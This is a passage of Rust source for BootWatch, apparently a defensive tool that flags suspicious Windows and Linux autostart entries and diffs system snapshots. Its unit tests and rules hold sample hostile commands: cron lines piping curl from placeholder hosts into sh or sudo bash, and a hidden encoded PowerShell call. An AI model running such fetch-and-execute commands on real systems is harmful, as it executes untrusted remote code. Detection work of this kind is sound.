//! The two judgements BootWatch makes: which entries deserve a look (flags), and what
//! changed between two snapshots. Both are fixed rules, written out below, so the same
//! input always gives the same answer.

use crate::model::{Entry, FileInfo, Kind, Signature, Snapshot};
use serde::Serialize;
use std::collections::HashMap;

// ---------------------------------------------------------------- flags

fn lower(s: &str) -> String {
    s.to_lowercase().replace('/', "\\")
}

/// The entry runs for every user or as a system account, not just for one user.
fn machine_wide(e: &Entry) -> bool {
    match e.kind {
        Kind::Service
        | Kind::Driver
        | Kind::Winlogon
        | Kind::BootExecute
        | Kind::AppInit
        | Kind::Lsa
        | Kind::Ifeo
        | Kind::WmiSubscription => true,
        Kind::Run | Kind::RunOnce | Kind::ActiveSetup => e.location.starts_with("HKLM"),
        Kind::StartupFolder => lower(&e.location).contains("\\programdata\\"),
        Kind::Task => e.detail.as_deref().is_some_and(|d| {
            [
                "runs as SYSTEM",
                "runs as LOCAL SERVICE",
                "runs as NETWORK SERVICE",
            ]
            .iter()
            .any(|a| d.contains(a))
        }),
        _ => false,
    }
}

const SCRIPT_HOSTS: [&str; 7] = [
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "powershell",
    "pwsh",
];

/// Why an entry deserves a look. An empty list means nothing stood out, not that it is safe.
pub fn flags(e: &Entry) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let cmd = e.command.to_lowercase();
    let windows_style = e.location.starts_with("HK")
        || e.location.contains('\\')
        || e.location.starts_with("Task Scheduler");

    match e.kind {
        Kind::Ifeo => out.push("runs in place of another program: rarely legitimate".into()),
        Kind::AppInit => {
            out.push("AppInit DLLs are loaded into most programs: rarely legitimate".into())
        }
        Kind::Preload => out.push("loaded into every program: rarely legitimate".into()),
        Kind::WmiSubscription => wmi_flags(e, &mut out),
        Kind::Winlogon | Kind::BootExecute
            if e.detail.as_deref() == Some("not the Windows default") =>
        {
            out.push("not the Windows default".into())
        }
        _ => {}
    }

    if let Some(f) = &e.file {
        file_flags(e, f, windows_style, &mut out);
    }

    // What the command line itself does.
    let program = program_name(&e.command);
    if SCRIPT_HOSTS.contains(&program.as_str())
        || e.file.as_ref().is_some_and(|f| {
            SCRIPT_HOSTS
                .iter()
                .any(|h| lower(&f.path).ends_with(&format!("\\{h}")))
        })
    {
        out.push(format!(
            "starts a script host ({})",
            program.trim_end_matches(".exe")
        ));
    }
    if (cmd.contains("powershell") || cmd.contains("pwsh"))
        && cmd.split_whitespace().any(encoded_switch)
    {
        out.push("hidden (encoded) PowerShell command".into());
    }
    if cmd.contains("http://") || cmd.contains("https://") || cmd.contains("ftp://") {
        out.push("contains a web address".into());
    }
    let fetch = cmd.contains("curl ") || cmd.contains("wget ");
    let shell_word = |w: &str| {
        let w = w.rsplit('/').next().unwrap_or(w);
        matches!(
            w,
            "sh" | "bash" | "dash" | "zsh" | "ksh" | "python" | "python3" | "perl"
        )
    };
    // `curl x | sh`, `curl x | sudo bash`, but not `curl x || sh y` or `curl x | sha256sum`.
    let piped_to_shell = cmd.replace("||", ";").split('|').skip(1).any(|part| {
        part.split_whitespace()
            .find(|w| !matches!(*w, "sudo" | "env" | "-e") && !w.contains('='))
            .is_some_and(shell_word)
    });
    let process_substitution = cmd.contains("<(curl") || cmd.contains("<(wget");
    if (fetch && piped_to_shell) || process_substitution {
        out.push("downloads and runs a script".into());
    }
    // An unquoted path with spaces: Windows tries each part up to a space first, so a
    // program planted at C:\Program.exe would run instead (a known way to gain rights).
    // Drivers are loaded by the kernel from the exact path, so spaces do not matter there.
    if windows_style
        && e.kind != Kind::Driver
        && machine_wide(e)
        && !e.command.trim_start().starts_with('"')
        && e.file.as_ref().is_some_and(|f| {
            let head = e.command.trim_start().split(".exe").next().unwrap_or("");
            f.path.contains(' ') && head.contains(' ') && !head.starts_with("COM handler")
        })
    {
        out.push(
            "path with spaces and no quotes: a program at an earlier space would run instead"
                .into(),
        );
    }
    out.dedup();
    out
}

fn wmi_flags(e: &Entry, out: &mut Vec<String>) {
    use crate::wmi::{NOT_BOUND, SCRIPT_IN_WMI, UNKNOWN_TYPE, class_of, runs_code};
    let detail = e.detail.as_deref().unwrap_or("");
    let bound = !detail.contains(NOT_BOUND);
    if bound && runs_code(class_of(e)) {
        out.push(
            "runs a program or script as SYSTEM when a Windows event happens: a known way to hide persistence"
                .into(),
        );
    }
    if bound && detail.contains(UNKNOWN_TYPE) {
        out.push("a WMI consumer type BootWatch does not know: what it does is not shown".into());
    }
    if e.command.contains(SCRIPT_IN_WMI) {
        out.push("the script is kept inside WMI, not in a file".into());
    }
}

/// `-e`, `-ec`, `-enc` ... `-encodedcommand`: every abbreviation PowerShell accepts.
fn encoded_switch(word: &str) -> bool {
    let word = word.to_ascii_lowercase();
    let w = word.trim_start_matches(['-', '/']);
    word.len() > w.len() && !w.is_empty() && (w == "ec" || "encodedcommand".starts_with(w))
}

/// Hidden folders in home folders that tools commonly install programs into.
const USUAL_HIDDEN: [&str; 20] = [
    ".local",
    ".cargo",
    ".config",
    ".npm",
    ".nvm",
    ".pyenv",
    ".rbenv",
    ".steam",
    ".var",
    ".dotnet",
    ".bun",
    ".deno",
    ".volta",
    ".sdkman",
    ".asdf",
    ".rustup",
    ".dropbox-dist",
    ".nix-profile",
    ".vscode",
    ".vscode-server",
];

fn file_flags(e: &Entry, f: &FileInfo, windows_style: bool, out: &mut Vec<String>) {
    if !f.exists {
        out.push("the file it runs is missing".into());
    } else if f.sha256.is_none()
        && let Some(p) = f
            .problem
            .as_ref()
            .filter(|p| p.as_str() != crate::fileinfo::STORE_ALIAS)
    {
        out.push(format!("the file could not be checked: {p}"));
    }
    match &f.signature {
        Signature::Unsigned => out.push("not signed".into()),
        Signature::Invalid { reason } => {
            out.push(format!("signature does not check out: {reason}"))
        }
        _ => {}
    }
    let p = lower(&f.path);
    if windows_style {
        if p.contains("\\temp\\") || p.contains("\\tmp\\") || p.contains("\\downloads\\") {
            out.push("runs from a temporary or downloads folder".into());
        } else if machine_wide(e) && p.contains("\\users\\") {
            out.push("runs for the whole computer from inside a user's folder".into());
        }
        if p.contains("\\users\\public\\") || p.contains("\\$recycle.bin\\") {
            out.push("runs from a folder any user can write to".into());
        }
    } else {
        let path = f.path.as_str();
        if ["/tmp/", "/var/tmp/", "/dev/shm/"]
            .iter()
            .any(|t| path.starts_with(t))
        {
            out.push("runs from a temporary folder".into());
        } else if e.kind != Kind::ShellStartup
            && path.split('/').any(|c| {
                c.len() > 1 && c.starts_with('.') && c != ".." && !USUAL_HIDDEN.contains(&c)
            })
        {
            out.push("runs from a hidden folder".into());
        }
        if f.world_writable && f.exists {
            out.push("any user can change this file".into());
        }
    }
}

/// The program at the start of a command line, lower case, without its folder.
fn program_name(command: &str) -> String {
    let first = command.trim().trim_start_matches('"');
    first
        .split(['"', ' '])
        .next()
        .unwrap_or("")
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or("")
        .to_lowercase()
}

const HOSTS: [&str; 6] = [
    "cmd.exe",
    "cmd",
    "rundll32.exe",
    "rundll32",
    "regsvr32.exe",
    "regsvr32",
];

/// Entries hidden from `list` unless --all: Microsoft's own signed files, with no flags.
/// Not when Microsoft's file is only a host (cmd, a script host, rundll32) for something else.
pub fn is_microsoft(e: &Entry) -> bool {
    let p = program_name(&e.command);
    if SCRIPT_HOSTS.contains(&p.as_str()) || HOSTS.contains(&p.as_str()) {
        return false;
    }
    // Windows' own WMI subscription runs no file: recognised by its exact definition.
    if e.kind == Kind::WmiSubscription {
        return e
            .detail
            .as_deref()
            .is_some_and(|d| d.ends_with("; Windows default"));
    }
    matches!(&e.file, Some(FileInfo { signature: Signature::Signed { by, .. }, .. })
        if by.starts_with("Microsoft Windows") || by == "Microsoft Corporation")
}

// ---------------------------------------------------------------- changes

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum ChangeKind {
    New,
    Removed,
    Changed,
    /// Only the file changed, and it is still validly signed by the same signer: an update.
    Updated,
    /// In the baseline, not seen now, and the place it lives could not be read (or was not
    /// looked at) this time: it may still be there.
    Unchecked,
}

#[derive(Debug, Clone, Serialize)]
pub struct Change {
    pub change: ChangeKind,
    /// The entry as it is now (as it was, for removed entries).
    pub entry: Entry,
    /// What is different, in words.
    pub what: Vec<String>,
    pub flags: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
pub struct Diff {
    pub baseline_at: String,
    pub checked_at: String,
    pub changes: Vec<Change>,
    /// Said when the two snapshots were not taken the same way.
    pub notes: Vec<String>,
}

impl Diff {
    pub fn count(&self, k: ChangeKind) -> usize {
        self.changes.iter().filter(|c| c.change == k).count()
    }
    /// Changes that are not signed updates.
    pub fn important(&self) -> usize {
        self.changes
            .iter()
            .filter(|c| c.change != ChangeKind::Updated)
            .count()
    }
}

/// Entry ids, with a counter added when the same id appears more than once (two identical
/// cron lines, for example) so each one is matched with its twin.
fn keyed(entries: &[Entry]) -> Vec<(String, &Entry)> {
    let mut seen: HashMap<String, usize> = HashMap::new();
    entries
        .iter()
        .map(|e| {
            let id = e.id();
            let n = seen.entry(id.clone()).or_default();
            *n += 1;
            (if *n == 1 { id } else { format!("{id}#{n}") }, e)
        })
        .collect()
}

fn signer(f: Option<&FileInfo>) -> String {
    match f.map(|f| &f.signature) {
        Some(Signature::Signed { by, .. }) => format!("signed by {by}"),
        Some(Signature::Unsigned) => "not signed".into(),
        Some(Signature::Invalid { reason }) => format!("bad signature ({reason})"),
        Some(Signature::NotChecked) | None => "not checked".into(),
    }
}

/// The same signer, whether found in the file or in a catalog (Windows moves files
/// between the two in updates).
fn same_signature(a: &Signature, b: &Signature) -> bool {
    match (a, b) {
        (Signature::Signed { by: x, .. }, Signature::Signed { by: y, .. }) => x == y,
        _ => a == b,
    }
}

/// The program's own name is the same, or one of the two runs could not read it (such as a
/// baseline saved by an older version): only a name that is there both times and differs
/// counts as a swap.
fn same_original_name(a: Option<&str>, b: Option<&str>) -> bool {
    match (a, b) {
        (Some(x), Some(y)) => x.eq_ignore_ascii_case(y),
        _ => true,
    }
}

/// Windows paths ignore case, Linux paths do not.
fn same_path(a: &str, b: &str) -> bool {
    if a.starts_with('/') {
        a == b
    } else {
        a.eq_ignore_ascii_case(b)
    }
}

fn compare(old: &Entry, new: &Entry) -> Option<(ChangeKind, Vec<String>)> {
    let mut what = Vec::new();
    if old.command != new.command {
        what.push(format!("command was: {}", old.command));
    }
    if old.detail != new.detail {
        what.push(format!(
            "was: {}",
            old.detail
                .as_deref()
                .filter(|d| !d.is_empty())
                .unwrap_or("(nothing)")
        ));
    }
    if old.definition.is_some() && new.definition.is_some() && old.definition != new.definition {
        what.push(
            match new.kind {
                Kind::WmiSubscription => {
                    "its definition changed (the consumer, a filter or a binding)"
                }
                _ => "its definition changed (the unit file or a drop-in)",
            }
            .into(),
        );
    }
    let (of, nf) = (old.file.as_ref(), new.file.as_ref());
    let mut file_only = false;
    match (of, nf) {
        (Some(a), Some(b)) if same_path(&a.path, &b.path) => {
            if a.exists && !b.exists {
                what.push("the file is now missing".into());
            } else if !a.exists && b.exists {
                what.push("the file is there again".into());
            } else if a.sha256.is_some() && b.sha256.is_some() {
                if a.sha256 != b.sha256 {
                    what.push("the file's contents changed".into());
                    file_only = true;
                }
            } else if a.exists
                && b.exists
                && (a.sha256 != b.sha256 || a.size != b.size || a.modified != b.modified)
            {
                // Without both hashes (unreadable, or too big), size and time are all there is.
                what.push("the file may have changed (it could not be hashed both times)".into());
            }
            if let (Some(x), Some(y)) = (a.mode, b.mode)
                && x != y
            {
                what.push(format!(
                    "its permissions changed from {:o} to {:o}",
                    x & 0o7777,
                    y & 0o7777
                ));
            }
            if !same_signature(&a.signature, &b.signature)
                && a.signature != Signature::NotChecked
                && b.signature != Signature::NotChecked
            {
                what.push(format!("was {}, now {}", signer(of), signer(nf)));
                file_only = false;
            }
        }
        (Some(a), Some(b)) => what.push(format!("the file was {}, now {}", a.path, b.path)),
        (Some(a), None) => what.push(format!(
            "no longer runs a file it can find (was {})",
            a.path
        )),
        (None, Some(b)) => what.push(format!("now runs {}", b.path)),
        (None, None) => {}
    }
    if what.is_empty() {
        return None;
    }
    // An update: same signer and the same program (its own name did not change). A file
    // swapped for another program by the same signer is a change, not an update.
    let signed_same = matches!(
        (of, nf),
        (Some(a), Some(b)) if matches!((&a.signature, &b.signature),
            (Signature::Signed { by: x, .. }, Signature::Signed { by: y, .. }) if x == y && x != "unknown signer")
            && same_original_name(a.original_name.as_deref(), b.original_name.as_deref())
    );
    if file_only
        && !signed_same
        && let (Some(a), Some(b)) = (of, nf)
        && a.original_name.is_some()
        && b.original_name.is_some()
        && !same_original_name(a.original_name.as_deref(), b.original_name.as_deref())
    {
        what.push(format!(
            "now a different program: {} (was {})",
            b.original_name.as_deref().unwrap_or("?"),
            a.original_name.as_deref().unwrap_or("?")
        ));
    }
    // Never an update when the new file has a flag of its own.
    let kind = if file_only && what.len() == 1 && signed_same && flags(new).is_empty() {
        ChangeKind::Updated
    } else {
        ChangeKind::Changed
    };
    Some((kind, what))
}

/// What changed from `old` to `new`.
pub fn diff(old: &Snapshot, new: &Snapshot) -> Diff {
    let before: HashMap<String, &Entry> = keyed(&old.entries).into_iter().collect();
    let after = keyed(&new.entries);
    let mut changes = Vec::new();
    for (id, e) in &after {
        match before.get(id) {
            None => changes.push(Change {
                change: ChangeKind::New,
                entry: (*e).clone(),
                what: Vec::new(),
                flags: flags(e),
            }),
            Some(o) => {
                if let Some((change, what)) = compare(o, e) {
                    changes.push(Change {
                        change,
                        entry: (*e).clone(),
                        what,
                        flags: flags(e),
                    });
                }
            }
        }
    }
    let now: std::collections::HashSet<&String> = after.iter().map(|(id, _)| id).collect();
    for (id, e) in keyed(&old.entries) {
        if !now.contains(&id) {
            // Not seen is not gone when its place could not be read this time.
            let (change, what) = if !e.kind.looked_for_in(new) {
                (
                    ChangeKind::Unchecked,
                    vec![format!(
                        "the newer snapshot did not look at {}s",
                        e.kind.label()
                    )],
                )
            } else if new.incomplete.contains(&e.kind) {
                (
                    ChangeKind::Unchecked,
                    vec![format!(
                        "not seen now, but some {} places could not be read this time (see Unreadable): it may still be there",
                        e.kind.label()
                    )],
                )
            } else {
                (ChangeKind::Removed, Vec::new())
            };
            changes.push(Change {
                change,
                entry: e.clone(),
                what,
                flags: Vec::new(),
            });
        }
    }
    let order = |k: ChangeKind| match k {
        ChangeKind::New => 0,
        ChangeKind::Changed => 1,
        ChangeKind::Removed => 2,
        ChangeKind::Unchecked => 3,
        ChangeKind::Updated => 4,
    };
    changes.sort_by(|a, b| {
        (order(a.change), a.entry.kind, a.entry.name.to_lowercase()).cmp(&(
            order(b.change),
            b.entry.kind,
            b.entry.name.to_lowercase(),
        ))
    });

    let mut notes = Vec::new();
    if old.os != new.os || old.scope != new.scope {
        notes.push(format!(
            "the two snapshots are of different systems ({} {}, and {} {})",
            old.os, old.scope, new.os, new.scope
        ));
    }
    // New entries of a kind the baseline did not look at, or could not fully read.
    let mut new_kinds: Vec<Kind> = changes
        .iter()
        .filter(|c| c.change == ChangeKind::New)
        .map(|c| c.entry.kind)
        .collect();
    new_kinds.dedup();
    for k in new_kinds {
        if !k.looked_for_in(old) {
            notes.push(format!(
                "the baseline was saved by a BootWatch that did not look at {}s: they show as new this once (`bootwatch accept` records them)",
                k.label()
            ));
        } else if old.incomplete.contains(&k) {
            notes.push(format!(
                "some {} places could not be read when the baseline was saved: entries there may show as new",
                k.label()
            ));
        }
    }
    if old.elevated != new.elevated {
        let (a, b) = if old.elevated {
            ("with", "without")
        } else {
            ("without", "with")
        };
        notes.push(format!(
            "the baseline was taken {a} administrator (root) rights and this check {b}: entries only one of them can read show as new or removed"
        ));
    }
    Diff {
        baseline_at: old.collected_at.clone(),
        checked_at: new.collected_at.clone(),
        changes,
        notes,
    }
}

/// Before a snapshot is accepted as the baseline: puts back the entries that could not be
/// checked, so they are not forgotten while their place cannot be read. Returns how many.
pub fn keep_unchecked(snap: &mut Snapshot, d: &Diff) -> usize {
    let kept: Vec<Entry> = d
        .changes
        .iter()
        .filter(|c| c.change == ChangeKind::Unchecked)
        .map(|c| c.entry.clone())
        .collect();
    let n = kept.len();
    snap.entries.extend(kept);
    n
}

#[cfg(test)]
mod tests {
    use super::*;

    pub fn file(path: &str, sha: &str, sig: Signature) -> FileInfo {
        FileInfo {
            path: path.into(),
            exists: true,
            size: Some(1),
            modified: Some("2026-01-01T00:00:00Z".into()),
            sha256: Some(sha.into()),
            signature: sig,
            problem: None,
            world_writable: false,
            original_name: None,
            mode: None,
        }
    }

    fn entry(kind: Kind, location: &str, name: &str, command: &str, f: Option<FileInfo>) -> Entry {
        Entry {
            kind,
            location: location.into(),
            name: name.into(),
            command: command.into(),
            detail: None,
            file: f,
            definition: None,
        }
    }

    fn signed(by: &str) -> Signature {
        Signature::Signed {
            by: by.into(),
            catalog: false,
        }
    }

    fn snap(entries: Vec<Entry>) -> Snapshot {
        Snapshot {
            schema: 1,
            tool: "bootwatch".into(),
            version: "0".into(),
            os: "windows".into(),
            scope: "this computer".into(),
            collected_at: "2026-12-01T00:00:00Z".into(),
            elevated: false,
            entries,
            gaps: Vec::new(),
            sources: None,
            incomplete: Vec::new(),
        }
    }

    const RUN: &str = r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run";

    #[test]
    fn new_removed_changed_and_updated() {
        let app = entry(
            Kind::Run,
            RUN,
            "App",
            r#""C:\App\app.exe""#,
            Some(file(r"C:\App\app.exe", "a", signed("App Ltd"))),
        );
        let gone = entry(Kind::Run, RUN, "Old", r"C:\Old\old.exe", None);
        let tool = entry(
            Kind::Run,
            RUN,
            "Tool",
            r"C:\Tool\t.exe",
            Some(file(r"C:\Tool\t.exe", "t", Signature::Unsigned)),
        );
        let old = snap(vec![app.clone(), gone, tool.clone()]);

        let mut app2 = app.clone();
        app2.file = Some(file(r"C:\App\app.exe", "b", signed("App Ltd"))); // an update by the same signer
        let mut tool2 = tool.clone();
        tool2.file = Some(file(r"C:\Tool\t.exe", "u", Signature::Unsigned)); // unsigned and changed
        let new_one = entry(
            Kind::Run,
            RUN,
            "Updater",
            r"C:\Users\me\AppData\Local\Temp\u.exe",
            None,
        );
        let new = snap(vec![app2, tool2, new_one]);

        let d = diff(&old, &new);
        let kinds: Vec<(ChangeKind, &str)> = d
            .changes
            .iter()
            .map(|c| (c.change, c.entry.name.as_str()))
            .collect();
        assert_eq!(
            kinds,
            [
                (ChangeKind::New, "Updater"),
                (ChangeKind::Changed, "Tool"),
                (ChangeKind::Removed, "Old"),
                (ChangeKind::Updated, "App"),
            ]
        );
        assert_eq!(d.important(), 3);
        assert_eq!(d.changes[1].what, ["the file's contents changed"]);
    }

    #[test]
    fn a_swap_for_another_program_by_the_same_signer_is_a_change() {
        let mut f = file(
            r"C:\Windows\System32\svc.exe",
            "1",
            signed("Microsoft Windows"),
        );
        f.original_name = Some("svc.exe".into());
        let a = entry(
            Kind::Service,
            "HKLM",
            "Svc",
            r"C:\Windows\System32\svc.exe",
            Some(f.clone()),
        );
        let mut b = a.clone();
        let mut g = f.clone();
        g.sha256 = Some("2".into());
        g.original_name = Some("Cmd.Exe".into());
        b.file = Some(g.clone());
        let d = diff(&snap(vec![a.clone()]), &snap(vec![b]));
        assert_eq!(d.changes[0].change, ChangeKind::Changed);
        assert!(
            d.changes[0]
                .what
                .iter()
                .any(|w| w.contains("now a different program: Cmd.Exe"))
        );
        // the same program, updated: an update (case of the name does not matter)
        let mut c = a.clone();
        g.original_name = Some("SVC.EXE".into());
        c.file = Some(g);
        assert_eq!(
            diff(&snap(vec![a]), &snap(vec![c])).changes[0].change,
            ChangeKind::Updated
        );
    }

    #[test]
    fn a_new_signer_is_a_change_not_an_update() {
        let a = entry(
            Kind::Run,
            RUN,
            "App",
            "app.exe",
            Some(file(r"C:\a.exe", "1", signed("App Ltd"))),
        );
        let mut b = a.clone();
        b.file = Some(file(r"C:\a.exe", "2", signed("Someone Else")));
        let d = diff(&snap(vec![a]), &snap(vec![b]));
        assert_eq!(d.changes[0].change, ChangeKind::Changed);
        assert!(d.changes[0].what.iter().any(|w| w.contains("Someone Else")));
    }

    #[test]
    fn same_state_is_no_change_and_case_does_not_matter() {
        let a = entry(
            Kind::Service,
            r"HKLM\SYSTEM\CurrentControlSet\Services",
            "Svc",
            "x.exe",
            None,
        );
        let mut b = a.clone();
        b.name = "SVC".into();
        assert!(
            diff(&snap(vec![a.clone()]), &snap(vec![b]))
                .changes
                .is_empty()
        );
        // the same command with a different detail is a change
        let mut c = a.clone();
        c.detail = Some("turned off in Task Manager".into());
        let d = diff(&snap(vec![a]), &snap(vec![c]));
        assert_eq!(d.changes[0].what, ["was: (nothing)"]);
    }

    #[test]
    fn renewed_windows_tasks_are_not_changes_unless_they_run_something_else() {
        let loc = r"Task Scheduler \SoftLanding\S-1-5-21-1";
        let a = entry(
            Kind::Task,
            loc,
            "SoftLandingDeferralTask-{737bd912-582e-481b-84bc-27e8a7b4634e}",
            "COM handler {AF28889E-B0FD-494C-9FB0-D3B058A96B34}",
            None,
        );
        let mut b = a.clone();
        b.name = "SoftLandingDeferralTask-{11111111-2222-3333-4444-555555555555}".into();
        assert!(
            diff(&snap(vec![a.clone()]), &snap(vec![b.clone()]))
                .changes
                .is_empty()
        );
        b.command = r"C:\Users\me\x.exe".into();
        let d = diff(&snap(vec![a]), &snap(vec![b]));
        assert_eq!(d.changes[0].change, ChangeKind::Changed);
    }

    #[test]
    fn twins_are_matched_one_to_one() {
        let line = entry(Kind::Cron, "/etc/crontab", "* * * * * root x", "x", None);
        let d = diff(&snap(vec![line.clone()]), &snap(vec![line.clone(), line]));
        assert_eq!(d.changes.len(), 1);
        assert_eq!(d.changes[0].change, ChangeKind::New);
    }

    #[test]
    fn notes_when_snapshots_differ() {
        let a = snap(vec![]);
        let mut b = snap(vec![]);
        b.elevated = true;
        assert!(diff(&a, &b).notes[0].contains("without administrator"));
    }

    #[test]
    fn flags_follow_the_rules() {
        let temp = entry(
            Kind::Run,
            RUN,
            "x",
            r"C:\Users\me\AppData\Local\Temp\x.exe",
            Some(file(
                r"C:\Users\me\AppData\Local\Temp\x.exe",
                "1",
                Signature::Unsigned,
            )),
        );
        assert_eq!(
            flags(&temp),
            ["not signed", "runs from a temporary or downloads folder"]
        );

        // a per-user app in AppData, signed, from HKCU: nothing stands out
        let user_app = entry(
            Kind::Run,
            RUN,
            "Chat",
            r"C:\Users\me\AppData\Local\Chat\chat.exe",
            Some(file(
                r"C:\Users\me\AppData\Local\Chat\chat.exe",
                "1",
                signed("Chat Inc"),
            )),
        );
        assert!(flags(&user_app).is_empty());

        // the same file as a service is worth a look
        let mut svc = user_app.clone();
        svc.kind = Kind::Service;
        assert_eq!(
            flags(&svc),
            ["runs for the whole computer from inside a user's folder"]
        );

        let ps = entry(
            Kind::Task,
            r"Task Scheduler \",
            "t",
            r#""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -w hidden -enc SQBFAFgA"#,
            Some(file(
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "1",
                signed("Microsoft Windows"),
            )),
        );
        assert_eq!(
            flags(&ps),
            [
                "starts a script host (powershell)",
                "hidden (encoded) PowerShell command"
            ]
        );

        let missing = entry(
            Kind::Run,
            RUN,
            "gone",
            r"C:\gone.exe",
            Some(FileInfo {
                exists: false,
                ..file(r"C:\gone.exe", "", Signature::NotChecked)
            }),
        );
        assert_eq!(flags(&missing), ["the file it runs is missing"]);
        let gone_temp = entry(
            Kind::Run,
            RUN,
            "t",
            r"C:\Users\me\AppData\Local\Temp\t.exe",
            Some(FileInfo {
                exists: false,
                ..file(
                    r"C:\Users\me\AppData\Local\Temp\t.exe",
                    "",
                    Signature::NotChecked,
                )
            }),
        );
        assert_eq!(
            flags(&gone_temp),
            [
                "the file it runs is missing",
                "runs from a temporary or downloads folder"
            ]
        );

        let cron = entry(
            Kind::Cron,
            "/etc/cron.d",
            "x",
            "curl -s http://example.invalid/x | sh",
            None,
        );
        assert_eq!(
            flags(&cron),
            ["contains a web address", "downloads and runs a script"]
        );

        let hidden = entry(
            Kind::Systemd,
            "/etc/systemd/system/multi-user.target.wants",
            "a.service",
            "/opt/.cache/a",
            Some(file("/opt/.cache/a", "1", Signature::NotChecked)),
        );
        assert_eq!(flags(&hidden), ["runs from a hidden folder"]);
        let mut ww = file("/usr/local/bin/b", "1", Signature::NotChecked);
        ww.world_writable = true;
        let writable = entry(
            Kind::Systemd,
            "/etc/systemd/system/multi-user.target.wants",
            "b.service",
            "/usr/local/bin/b",
            Some(ww),
        );
        assert_eq!(flags(&writable), ["any user can change this file"]);
    }

    #[test]
    fn definitions_permissions_and_unhashed_files() {
        let mut a = entry(
            Kind::Systemd,
            "/etc/systemd/system/multi-user.target.wants",
            "x.service",
            "/usr/bin/x",
            None,
        );
        a.definition = Some("1".into());
        let mut b = a.clone();
        b.definition = Some("2".into());
        assert!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].what[0].contains("definition changed")
        );

        let mut f = file("/etc/rc.local", "1", Signature::NotChecked);
        f.mode = Some(0o100644);
        let a = entry(
            Kind::RcLocal,
            "/etc",
            "rc.local",
            "/etc/rc.local",
            Some(f.clone()),
        );
        let mut b = a.clone();
        f.mode = Some(0o100755);
        b.file = Some(f);
        assert_eq!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].what,
            ["its permissions changed from 644 to 755"]
        );

        let mut big = file(r"C:\big.exe", "", Signature::NotChecked);
        big.sha256 = None;
        let a = entry(Kind::Run, RUN, "big", r"C:\big.exe", Some(big.clone()));
        let mut b = a.clone();
        big.size = Some(2);
        b.file = Some(big);
        assert!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].what[0].contains("may have changed")
        );
    }

    #[test]
    fn flag_details() {
        assert!(
            encoded_switch("-e")
                && encoded_switch("-En")
                && encoded_switch("/encodedCommand")
                && encoded_switch("-ec")
        );
        assert!(
            !encoded_switch("-ep")
                && !encoded_switch("-executionpolicy")
                && !encoded_switch("enc")
                && !encoded_switch("-")
        );
        let sha = entry(
            Kind::Cron,
            "/etc/crontab",
            "x",
            "curl -s https://example.invalid/f | sha256sum",
            None,
        );
        assert_eq!(flags(&sha), ["contains a web address"]);
        let cargo = entry(
            Kind::Systemd,
            "/x",
            "a.service",
            "/home/ann/.cargo/bin/a",
            Some(file("/home/ann/.cargo/bin/a", "1", Signature::NotChecked)),
        );
        assert!(flags(&cargo).is_empty());
        let unquoted = entry(
            Kind::Service,
            r"HKLM\SYSTEM\CurrentControlSet\Services",
            "Svc",
            r"C:\Program Files\Vendor App\svc.exe -k",
            Some(file(
                r"C:\Program Files\Vendor App\svc.exe",
                "1",
                signed("Vendor"),
            )),
        );
        assert_eq!(
            flags(&unquoted),
            ["path with spaces and no quotes: a program at an earlier space would run instead"]
        );
        // a cmd.exe entry is never hidden as "Microsoft's own"
        let cmd = entry(
            Kind::Run,
            RUN,
            "c",
            r"cmd.exe /c start x",
            Some(file(
                r"C:\Windows\System32\cmd.exe",
                "1",
                signed("Microsoft Windows"),
            )),
        );
        assert!(!is_microsoft(&cmd));
    }

    #[test]
    fn a_flagged_or_unknown_signer_file_is_never_just_an_update() {
        let a = entry(
            Kind::Run,
            RUN,
            "A",
            "a.exe",
            Some(file(r"C:\Users\Public\a.exe", "1", signed("Vendor"))),
        );
        let mut b = a.clone();
        b.file = Some(file(r"C:\Users\Public\a.exe", "2", signed("Vendor")));
        assert_eq!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].change,
            ChangeKind::Changed
        );
        let a = entry(
            Kind::Run,
            RUN,
            "A",
            "a.exe",
            Some(file(r"C:\a.exe", "1", signed("unknown signer"))),
        );
        let mut b = a.clone();
        b.file = Some(file(r"C:\a.exe", "2", signed("unknown signer")));
        assert_eq!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].change,
            ChangeKind::Changed
        );
    }

    #[test]
    fn catalog_moves_and_unknown_original_names_are_still_updates() {
        let mut fa = file(
            r"C:\a.exe",
            "1",
            Signature::Signed {
                by: "Vendor".into(),
                catalog: false,
            },
        );
        fa.original_name = None; // a baseline from before original names were recorded
        let a = entry(Kind::Run, RUN, "A", r"C:\a.exe", Some(fa));
        let mut fb = file(
            r"C:\a.exe",
            "2",
            Signature::Signed {
                by: "Vendor".into(),
                catalog: true,
            },
        );
        fb.original_name = Some("A.EXE".into());
        let mut b = a.clone();
        b.file = Some(fb);
        let d = diff(&snap(vec![a]), &snap(vec![b]));
        assert_eq!(
            d.changes[0].change,
            ChangeKind::Updated,
            "{:?}",
            d.changes[0].what
        );
    }

    #[test]
    fn shell_lines_that_fetch() {
        let f = |c: &str| flags(&entry(Kind::Cron, "/etc/crontab", "x", c, None));
        assert!(
            f("curl -s http://x.invalid/a | sudo bash")
                .contains(&"downloads and runs a script".to_string())
        );
        assert!(
            f("bash <(curl -s http://x.invalid/a)")
                .contains(&"downloads and runs a script".to_string())
        );
        assert!(
            !f("curl -s http://x.invalid/a || sh /opt/fallback.sh")
                .contains(&"downloads and runs a script".to_string())
        );
    }

    #[test]
    fn microsoft_entries() {
        let e = entry(
            Kind::Service,
            "HKLM",
            "s",
            "s",
            Some(file("s", "1", signed("Microsoft Windows Publisher"))),
        );
        assert!(is_microsoft(&e));
        let e = entry(
            Kind::Service,
            "HKLM",
            "s",
            "s",
            Some(file("s", "1", signed("Microsoftt Ltd"))),
        );
        assert!(!is_microsoft(&e));
    }

    fn wmi_entry(class: &str, command: &str, bound: bool) -> Entry {
        let mut detail = format!("{class}; runs as SYSTEM");
        if bound {
            detail.push_str("; when: SELECT * FROM __TimerEvent (filter t)");
